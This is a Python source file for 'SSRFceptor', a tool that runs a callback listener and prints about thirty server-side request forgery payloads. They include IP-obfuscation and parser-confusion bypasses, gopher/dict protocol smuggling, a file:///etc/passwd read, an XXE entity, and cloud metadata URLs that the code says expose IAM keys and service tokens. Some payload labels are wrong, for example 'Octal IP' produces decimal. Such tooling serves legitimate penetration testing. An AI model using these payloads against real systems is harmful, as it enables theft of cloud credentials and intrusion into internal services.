#!/usr/bin/env python3
"""
SSRFceptor — Blind SSRF Detector via Webhook Callbacks + Out-of-Band Payloads
Detect server-side request forgery using OOB HTTP/DNS callbacks.
"""

import sys
import os
import json
import time
import hashlib
import argparse
import secrets
import threading
import socket
import ssl
import uuid
from datetime import datetime, timezone
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import urlparse, quote
from collections import defaultdict

try:
    from rich.console import Console
    from rich.table import Table
    from rich.panel import Panel
    from rich.text import Text
    from rich.live import Live
    from rich.tree import Tree
    from rich import box
    from rich.columns import Columns
except ImportError:
    sys.exit("[!] pip install rich")

console = Console()

# ─────────────────────────────────────────────
# SSRFceptor ASCII Banner
# ─────────────────────────────────────────────
ASCII_ART = [
    "████   ███  ████    ███  ███  █   █   ",
    "█░░░█ █ ░░█ █░░░█    █░░█ ░░█  █ █ ░  ",
    "████░░█░ ░█░█░░░█░   █░░█░ ░█░  █ ░ ░ ",
    "█░░░█ █░░ █░█░░ █░█  █░░█░░ █░░█ █ ░  ",
    "████░░ ███ ░████ ░░██ ░░ ███ ░█ ░ █   ",
    " ░░░░ ░ ░░░ ░░░░░ ░ ░░ ░  ░░░ ░░ ░ ░  ",
    "  ░░░░   ░░░  ░░░░   ░░    ░░░  ░   ░  ",
]

CALLBACK_LOG = []
ACTIVE_PAYLOADS = {}

# ─────────────────────────────────────────────
# Callback Server
# ─────────────────────────────────────────────
class CallbackHandler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        pass

    def _handle(self):
        token = self.path.strip("/")
        client_ip = self.client_address[0]
        timestamp = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
        method = self.command
        headers = dict(self.headers)
        content_length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(content_length).decode("utf-8", errors="replace") if content_length else ""

        entry = {
            "time": timestamp,
            "ip": client_ip,
            "method": method,
            "path": self.path,
            "token": token,
            "headers": headers,
            "body": body[:2000] if body else None,
        }
        CALLBACK_LOG.append(entry)

        label = ACTIVE_PAYLOADS.get(token, "unknown")

        console.print()
        console.print(f"[bold green]  ┌─── SSRF CALLBACK DETECTED ───[/bold green]")
        console.print(f"[bold green]  │[/bold green] [bold cyan]Time:[/bold cyan]    {timestamp}")
        console.print(f"[bold green]  │[/bold green] [bold cyan]Source:[/bold cyan]  {client_ip}")
        console.print(f"[bold green]  │[/bold green] [bold cyan]Method:[/bold cyan]  {method} {self.path}")
        console.print(f"[bold green]  │[/bold green] [bold cyan]Payload:[/bold cyan] {label}")
        console.print(f"[bold green]  │[/bold green] [bold cyan]Token:[/bold cyan]   {token}")
        if headers.get("Host"):
            console.print(f"[bold green]  │[/bold green] [bold cyan]Host:[/bold cyan]    {headers['Host']}")
        if headers.get("User-Agent"):
            console.print(f"[bold green]  │[/bold green] [bold cyan]UA:[/bold cyan]      {headers['User-Agent']}")
        if body:
            console.print(f"[bold green]  │[/bold green] [bold cyan]Body:[/bold cyan]    {body[:200]}")
        console.print(f"[bold green]  └───────────────────────────────[/bold green]")
        console.print()
        console.print("[bold yellow]  > Waiting for more callbacks...[/bold yellow]")
        sys.stdout.flush()

        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(b"OK")

    def do_GET(self):
        self._handle()

    def do_POST(self):
        self._handle()

    def do_PUT(self):
        self._handle()

    def do_OPTIONS(self):
        self._handle()


def start_server(host, port):
    server = HTTPServer((host, port), CallbackHandler)
    server.daemon_threads = True
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server


# ─────────────────────────────────────────────
# Payload Generator
# ─────────────────────────────────────────────
def gen_token():
    return secrets.token_hex(8)


def gen_webhook_url(host, port, token, scheme="http"):
    if host in ("0.0.0.0", "127.0.0.1", "::"):
        host = "127.0.0.1"
    return f"{scheme}://{host}:{port}/{token}"


def generate_payloads(host, port, context="url"):
    payloads = []
    token = gen_token()

    label_basic = "Basic OOB"
    payloads.append({
        "label": label_basic,
        "payload": gen_webhook_url(host, port, token),
        "token": token,
        "context": "GET/POST param",
    })
    ACTIVE_PAYLOADS[token] = label_basic

    label_dns = "DNS Rebind"
    token2 = gen_token()
    payloads.append({
        "label": label_dns,
        "payload": f"{token2}.attacker.{host.replace('.', '-').replace(':', '-')}.dnsrebinder.net",
        "token": token2,
        "context": "DNS lookup",
    })
    ACTIVE_PAYLOADS[token2] = label_dns

    label_hex = "Hex IP"
    token3 = gen_token()
    hex_ip = hex(int(socket.inet_aton(host if host not in ("0.0.0.0", "::") else "127.0.0.1").hex(), 16))
    payloads.append({
        "label": label_hex,
        "payload": f"http://{hex_ip}:{port}/{token3}",
        "token": token3,
        "context": "IP obfuscation",
    })
    ACTIVE_PAYLOADS[token3] = label_hex

    token4 = gen_token()
    ip_parts = (host if host not in ("0.0.0.0", "::") else "127.0.0.1").split(".")
    octal_ip = ".".join(str(int(p)) for p in ip_parts)
    payloads.append({
        "label": "Octal IP",
        "payload": f"http://{octal_ip}:{port}/{token4}",
        "token": token4,
        "context": "IP obfuscation",
    })
    ACTIVE_PAYLOADS[token4] = "Octal IP"

    token5 = gen_token()
    payloads.append({
        "label": "IPv6 Loopback",
        "payload": f"http://[::1]:{port}/{token5}",
        "token": token5,
        "context": "IPv6 bypass",
    })
    ACTIVE_PAYLOADS[token5] = "IPv6 Loopback"

    token6 = gen_token()
    payloads.append({
        "label": "IPv6 Full",
        "payload": f"http://[0000:0000:0000:0000:0000:0000:0000:0001]:{port}/{token6}",
        "token": token6,
        "context": "IPv6 bypass",
    })
    ACTIVE_PAYLOADS[token6] = "IPv6 Full"

    token7 = gen_token()
    payloads.append({
        "label": "Decimal IP",
        "payload": f"http://2130706433:{port}/{token7}",
        "token": token7,
        "context": "IP obfuscation (127.0.0.1 as decimal)",
    })
    ACTIVE_PAYLOADS[token7] = "Decimal IP"

    token8 = gen_token()
    payloads.append({
        "label": "URL-encoded @",
        "payload": f"http://127.0.0.1%40{port}/{token8}",
        "token": token8,
        "context": "Parser confusion",
    })
    ACTIVE_PAYLOADS[token8] = "URL-encoded @"

    token9 = gen_token()
    payloads.append({
        "label": "Backslash trick",
        "payload": f"http://127.0.0.1\\@{port}/{token9}",
        "token": token9,
        "context": "Parser confusion",
    })
    ACTIVE_PAYLOADS[token9] = "Backslash trick"

    token10 = gen_token()
    payloads.append({
        "label": "Tab injection",
        "payload": f"http://127.0.0.1%09:{port}/{token10}",
        "token": token10,
        "context": "Parser confusion",
    })
    ACTIVE_PAYLOADS[token10] = "Tab injection"

    token11 = gen_token()
    payloads.append({
        "label": "Newline injection",
        "payload": f"http://127.0.0.1%0d%0aHost:127.0.0.1:{port}/{token11}",
        "token": token11,
        "context": "CRLF injection",
    })
    ACTIVE_PAYLOADS[token11] = "Newline injection"

    token12 = gen_token()
    payloads.append({
        "label": "Gopher protocol",
        "payload": f"gopher://127.0.0.1:{port}/_{token12}",
        "token": token12,
        "context": "Protocol smuggling",
    })
    ACTIVE_PAYLOADS[token12] = "Gopher protocol"

    token13 = gen_token()
    payloads.append({
        "label": "Dict protocol",
        "payload": f"dict://127.0.0.1:{port}/{token13}",
        "token": token13,
        "context": "Protocol smuggling",
    })
    ACTIVE_PAYLOADS[token13] = "Dict protocol"

    token14 = gen_token()
    payloads.append({
        "label": "File protocol",
        "payload": f"file:///etc/passwd",
        "token": "",
        "context": "Local file read",
    })

    token15 = gen_token()
    payloads.append({
        "label": "Alias DNS",
        "payload": f"{token15}.c.<host>.attacker.com",
        "token": token15,
        "context": "DNS subdomain callback",
    })
    ACTIVE_PAYLOADS[token15] = "Alias DNS"

    token16 = gen_token()
    payloads.append({
        "label": "URL shortener style",
        "payload": f"http://0x7f000001:{port}/{token16}",
        "token": token16,
        "context": "Hex IP",
    })
    ACTIVE_PAYLOADS[token16] = "URL shortener hex"

    token17 = gen_token()
    payloads.append({
        "label": "Reversed IP",
        "payload": f"http://1.0.0.127:{port}/{token17}",
        "token": token17,
        "context": "Reversed IP octets",
    })
    ACTIVE_PAYLOADS[token17] = "Reversed IP"

    token18 = gen_token()
    zero_ip = ".".join(f"{int(p):04d}" for p in (host if host not in ("0.0.0.0", "::") else "127.0.0.1").split("."))
    payloads.append({
        "label": "Zero-padded IP",
        "payload": f"http://{zero_ip}:{port}/{token18}",
        "token": token18,
        "context": "Zero-padded IP",
    })
    ACTIVE_PAYLOADS[token18] = "Zero-padded IP"

    token19 = gen_token()
    payloads.append({
        "label": "Meta refresh",
        "payload": f"<meta http-equiv=\"refresh\" content=\"0;url=http://{host}:{port}/{token19}\">",
        "token": token19,
        "context": "HTML injection",
    })
    ACTIVE_PAYLOADS[token19] = "Meta refresh"

    token20 = gen_token()
    payloads.append({
        "label": "XSS image tag",
        "payload": f"<img src=\"http://{host}:{port}/{token20}\" />",
        "token": token20,
        "context": "HTML injection",
    })
    ACTIVE_PAYLOADS[token20] = "XSS image tag"

    token21 = gen_token()
    payloads.append({
        "label": "CORS preflight",
        "payload": f"http://{host}:{port}/{token21}",
        "token": token21,
        "context": "CORS Origin header",
    })
    ACTIVE_PAYLOADS[token21] = "CORS preflight"

    token22 = gen_token()
    payloads.append({
        "label": "AWS metadata",
        "payload": "http://169.254.169.254/latest/meta-data/",
        "token": "",
        "context": "AWS SSRF (metadata)",
    })

    token23 = gen_token()
    payloads.append({
        "label": "GCP metadata",
        "payload": "http://metadata.google.internal/computeMetadata/v1/",
        "token": "",
        "context": "GCP SSRF (metadata)",
    })

    token24 = gen_token()
    payloads.append({
        "label": "Azure metadata",
        "payload": "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
        "token": "",
        "context": "Azure SSRF (metadata)",
    })

    token25 = gen_token()
    payloads.append({
        "label": "Cloudflare metadata",
        "payload": "http://100.100.100.200/latest/meta-data/",
        "token": "",
        "context": "Alibaba Cloud SSRF",
    })

    token26 = gen_token()
    payloads.append({
        "label": "Short hostname",
        "payload": f"http://localhost:{port}/{token26}",
        "token": token26,
        "context": "Hostname bypass",
    })
    ACTIVE_PAYLOADS[token26] = "Short hostname"

    token27 = gen_token()
    payloads.append({
        "label": "Null byte",
        "payload": f"http://127.0.0.1%00:{port}/{token27}",
        "token": token27,
        "context": "Null byte truncation",
    })
    ACTIVE_PAYLOADS[token27] = "Null byte"

    token28 = gen_token()
    payloads.append({
        "label": "Double URL encode",
        "payload": f"http://127.0.0.1%253a{port}/{token28}",
        "token": token28,
        "context": "Double URL encoding",
    })
    ACTIVE_PAYLOADS[token28] = "Double URL encode"

    token29 = gen_token()
    payloads.append({
        "label": "Enclosed digits",
        "payload": f"http://①②⑦.⓪.⓪.①:{port}/{token29}",
        "token": token29,
        "context": "Unicode IP",
    })
    ACTIVE_PAYLOADS[token29] = "Unicode IP"

    token30 = gen_token()
    payloads.append({
        "label": "Mixed case",
        "payload": f"http://LoCaLhOsT:{port}/{token30}",
        "token": token30,
        "context": "Case variation",
    })
    ACTIVE_PAYLOADS[token30] = "Mixed case"

    return payloads


# ─────────────────────────────────────────────
# Display Functions
# ─────────────────────────────────────────────
def show_banner():
    console.clear()
    for line in ASCII_ART:
        console.print(f"[bold red]{line}[/bold red]", justify="center")
    console.print()
    console.print("[bold white]  Blind SSRF Detector · Webhook Callbacks · OOB Payloads[/bold white]", justify="center")
    console.print("[bold red]  Made by b0dj0x · https://b0dj0x.cc[/bold red]", justify="center")
    console.print()


def show_payloads(payloads):
    table = Table(title="Generated SSRF Payloads", box=box.ROUNDED, border_style="cyan", padding=(0, 1))
    table.add_column("#", style="dim", width=3)
    table.add_column("Label", style="bold yellow", min_width=20)
    table.add_column("Payload", style="bold white", min_width=40, no_wrap=False)
    table.add_column("Context", style="green", min_width=18)

    categories = defaultdict(list)
    for i, p in enumerate(payloads):
        ctx = p["context"]
        categories[ctx].append((i, p))

    idx = 0
    for ctx, items in categories.items():
        for i, p in items:
            idx += 1
            table.add_row(str(idx), p["label"], p["payload"], p["context"])

    console.print(table)
    console.print()


def show_cloud_metadata():
    table = Table(title="Cloud Metadata SSRF Targets", box=box.ROUNDED, border_style="red", padding=(0, 1))
    table.add_column("Cloud", style="bold cyan", width=10)
    table.add_column("Metadata URL", style="bold white")
    table.add_column("Data Available", style="green")

    table.add_row("AWS", "http://169.254.169.254/latest/meta-data/", "IAM keys, user-data, tokens")
    table.add_row("GCP", "http://metadata.google.internal/computeMetadata/v1/", "Project info, tokens")
    table.add_row("Azure", "http://169.254.169.254/metadata/instance?api-version=2021-02-01", "VM config, managed identity")
    table.add_row("Alibaba", "http://100.100.100.200/latest/meta-data/", "RAM role credentials")
    table.add_row("DigitalOcean", "http://169.254.169.254/metadata/v1/", "Droplet info")
    table.add_row("Kubernetes", "https://kubernetes.default.svc/", "Service account tokens")
    table.add_row("Docker", "http://unix:/var/run/docker.sock:/containers/json", "Container info")

    console.print(table)
    console.print()


def show_usage_examples(host, port):
    table = Table(title="Copy-Paste Payloads for Target", box=box.ROUNDED, border_style="green", padding=(0, 1))
    table.add_column("Injection Point", style="bold cyan", width=20)
    table.add_column("Payload", style="bold white", min_width=40, no_wrap=False)

    examples = [
        ("GET parameter", f"?url=http://{host}:{port}/TOKEN"),
        ("POST body (JSON)", f'{{"url": "http://{host}:{port}/TOKEN"}}'),
        ("POST body (form)", f"callback=http://{host}:{port}/TOKEN"),
        ("HTTP Header", f"X-Forwarded-Host: {host}:{port}"),
        ("Referer header", f"Referer: http://{host}:{port}/TOKEN"),
        ("XML entity", f'<!ENTITY xxe SYSTEM "http://{host}:{port}/TOKEN">'),
        ("CORS origin", f"Origin: http://{host}:{port}"),
        ("Webhook URL field", f"http://{host}:{port}/TOKEN"),
    ]

    for label, payload in examples:
        table.add_row(label, payload)

    console.print(table)
    console.print()


# ─────────────────────────────────────────────
# Webhook Integration
# ─────────────────────────────────────────────
WEBHOOK_SERVICES = [
    {"name": "Interactsh", "url": "https://interact.sh", "register": "curl -s https://interact.sh/register", "free": True},
    {"name": "Burp Collaborator", "url": "https://portswigger.net/burp/collaborator", "register": "Burp Suite Pro only", "free": False},
    {"name": "webhook.site", "url": "https://webhook.site", "register": "Visit https://webhook.site for free URL", "free": True},
    {"name": "requestbin", "url": "https://requestbin.com", "register": "Visit https://requestbin.com", "free": True},
    {"name": "hookbin", "url": "https://hookbin.com", "register": "Visit https://hookbin.com", "free": True},
]


def show_webhook_services():
    table = Table(title="Free Webhook / OOB Services", box=box.ROUNDED, border_style="magenta", padding=(0, 1))
    table.add_column("Service", style="bold cyan", width=18)
    table.add_column("URL", style="bold white")
    table.add_column("Free?", style="green", width=6)

    for svc in WEBHOOK_SERVICES:
        free_label = "[green]YES[/green]" if svc["free"] else "[red]NO[/red]"
        table.add_row(svc["name"], svc["url"], free_label)

    console.print(table)
    console.print()
    console.print("[dim]  Tip: Use Interactsh for fully automated OOB detection in CI/CD pipelines[/dim]")
    console.print()


# ─────────────────────────────────────────────
# Attack Scenarios
# ─────────────────────────────────────────────
def show_attack_scenarios():
    scenarios = [
        ("URL Import", "App fetches user-provided URL (e.g., RSS reader, PDF generator)", "GET /fetch?url=http://TARGET"),
        ("Webhook URL", "App stores webhook URL and triggers it on events", "POST /webhook {url: http://TARGET}"),
        ("PDF Generation", "HTML-to-PDF service requests resources", "img/src/iframe pointing to TARGET"),
        ("Image Proxy", "App proxies images through server", "GET /proxy?url=http://TARGET"),
        ("File Upload", "App processes uploaded file with embedded URLs", "Upload SVG/HTML with entity"),
        ("SSO / OAuth", "Callback URL manipulation", "redirect_uri=http://TARGET"),
        ("Email HTML", "Email template with img tags", "Email body with <img src=http://TARGET>"),
        ("Webhook integrations", "Slack/Discord/GitHub webhook fields", "Webhook URL field"),
        ("API Gateway", "GraphQL/REST endpoint with URL field", "query { fetch(url: TARGET) }"),
        ("CI/CD Pipeline", "Build scripts fetch from user-provided URLs", "yaml/json with url field"),
    ]

    table = Table(title="Common SSRF Attack Scenarios", box=box.ROUNDED, border_style="yellow", padding=(0, 1))
    table.add_column("#", style="dim", width=3)
    table.add_column("Scenario", style="bold cyan", width=22)
    table.add_column("Description", style="white", min_width=35)
    table.add_column("Example Injection", style="green", min_width=30)

    for i, (name, desc, example) in enumerate(scenarios, 1):
        table.add_row(str(i), name, desc, example)

    console.print(table)
    console.print()


# ─────────────────────────────────────────────
# Export
# ─────────────────────────────────────────────
def export_results(host, port, payloads, output):
    data = {
        "ssrfceptor": {
            "generated": datetime.now(timezone.utc).isoformat(),
            "server": f"{host}:{port}",
            "payload_count": len(payloads),
            "payloads": payloads,
            "callbacks": CALLBACK_LOG,
        }
    }

    if output:
        path = output
    else:
        path = f"ssrfceptor-{int(time.time())}.json"

    with open(path, "w") as f:
        json.dump(data, f, indent=2)
    console.print(f"[green]  Results exported to {path}[/green]")


# ─────────────────────────────────────────────
# Main CLI
# ─────────────────────────────────────────────
def main():
    parser = argparse.ArgumentParser(
        prog="ssrfceptor",
        description="SSRFceptor — Blind SSRF Detector via Webhook Callbacks + OOB Payloads",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  ssrfceptor serve                          Start webhook listener on :9999
  ssrfceptor serve -p 8888 -b 0.0.0.0       Listen on all interfaces, port 8888
  ssrfceptor payloads                       Generate OOB payloads for localhost
  ssrfceptor payloads -H 1.2.3.4            Payloads for custom IP
  ssrfceptor payloads -c                    Include cloud metadata payloads
  ssrfceptor scenarios                      Show common SSRF attack scenarios
  ssrfceptor webhooks                       List free webhook services
  ssrfceptor serve --export results.json    Export callbacks to file
        """,
    )

    sub = parser.add_subparsers(dest="command", help="Command to run")

    serve_parser = sub.add_parser("serve", help="Start webhook callback listener")
    serve_parser.add_argument("-H", "--host", default="127.0.0.1", help="Bind host (default: 127.0.0.1)")
    serve_parser.add_argument("-p", "--port", type=int, default=9999, help="Bind port (default: 9999)")
    serve_parser.add_argument("-o", "--output", help="Export results to JSON file")
    serve_parser.add_argument("--no-cloud", action="store_true", help="Hide cloud metadata payloads")
    serve_parser.add_argument("--no-scenarios", action="store_true", help="Hide attack scenarios")

    payload_parser = sub.add_parser("payloads", help="Generate SSRF OOB payloads")
    payload_parser.add_argument("-H", "--host", default="127.0.0.1", help="Callback host (default: 127.0.0.1)")
    payload_parser.add_argument("-p", "--port", type=int, default=9999, help="Callback port (default: 9999)")
    payload_parser.add_argument("-c", "--cloud", action="store_true", help="Include cloud metadata payloads")
    payload_parser.add_argument("-o", "--output", help="Export payloads to JSON file")

    sub.add_parser("scenarios", help="Show common SSRF attack scenarios")
    sub.add_parser("webhooks", help="List free webhook/OOB services")

    args = parser.parse_args()

    if not args.command:
        parser.print_help()
        sys.exit(0)

    show_banner()

    if args.command == "serve":
        host = args.host
        port = args.port

        try:
            server = start_server(host, port)
        except OSError as e:
            console.print(f"[bold red]  Failed to start server on {host}:{port} — {e}[/bold red]")
            sys.exit(1)

        console.print(f"[bold green]  Webhook server running on {host}:{port}[/bold green]")
        console.print(f"[cyan]  Callback URL: http://{host}:{port}/<token>[/cyan]")
        console.print()

        payloads = generate_payloads(host, port)
        show_payloads(payloads)

        if not args.no_cloud:
            show_cloud_metadata()

        if not args.no_scenarios:
            show_attack_scenarios()

        show_usage_examples(host, port)

        console.print("[bold yellow]  > Waiting for SSRF callbacks...[/bold yellow]")
        console.print("[dim]  > Press Ctrl+C to stop and export results[/dim]")
        console.print()

        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            console.print()
            console.print(f"\n[bold cyan]  Total callbacks received: {len(CALLBACK_LOG)}[/bold cyan]")
            if args.output:
                export_results(host, port, payloads, args.output)
            elif CALLBACK_LOG:
                export_results(host, port, payloads, None)
            console.print("[bold green]  Server stopped.[/bold green]")

    elif args.command == "payloads":
        host = args.host
        port = args.port
        payloads = generate_payloads(host, port)
        show_payloads(payloads)

        if args.cloud:
            show_cloud_metadata()

        show_usage_examples(host, port)

        if args.output:
            export_results(host, port, payloads, args.output)

    elif args.command == "scenarios":
        show_attack_scenarios()

    elif args.command == "webhooks":
        show_webhook_services()


if __name__ == "__main__":
    main()
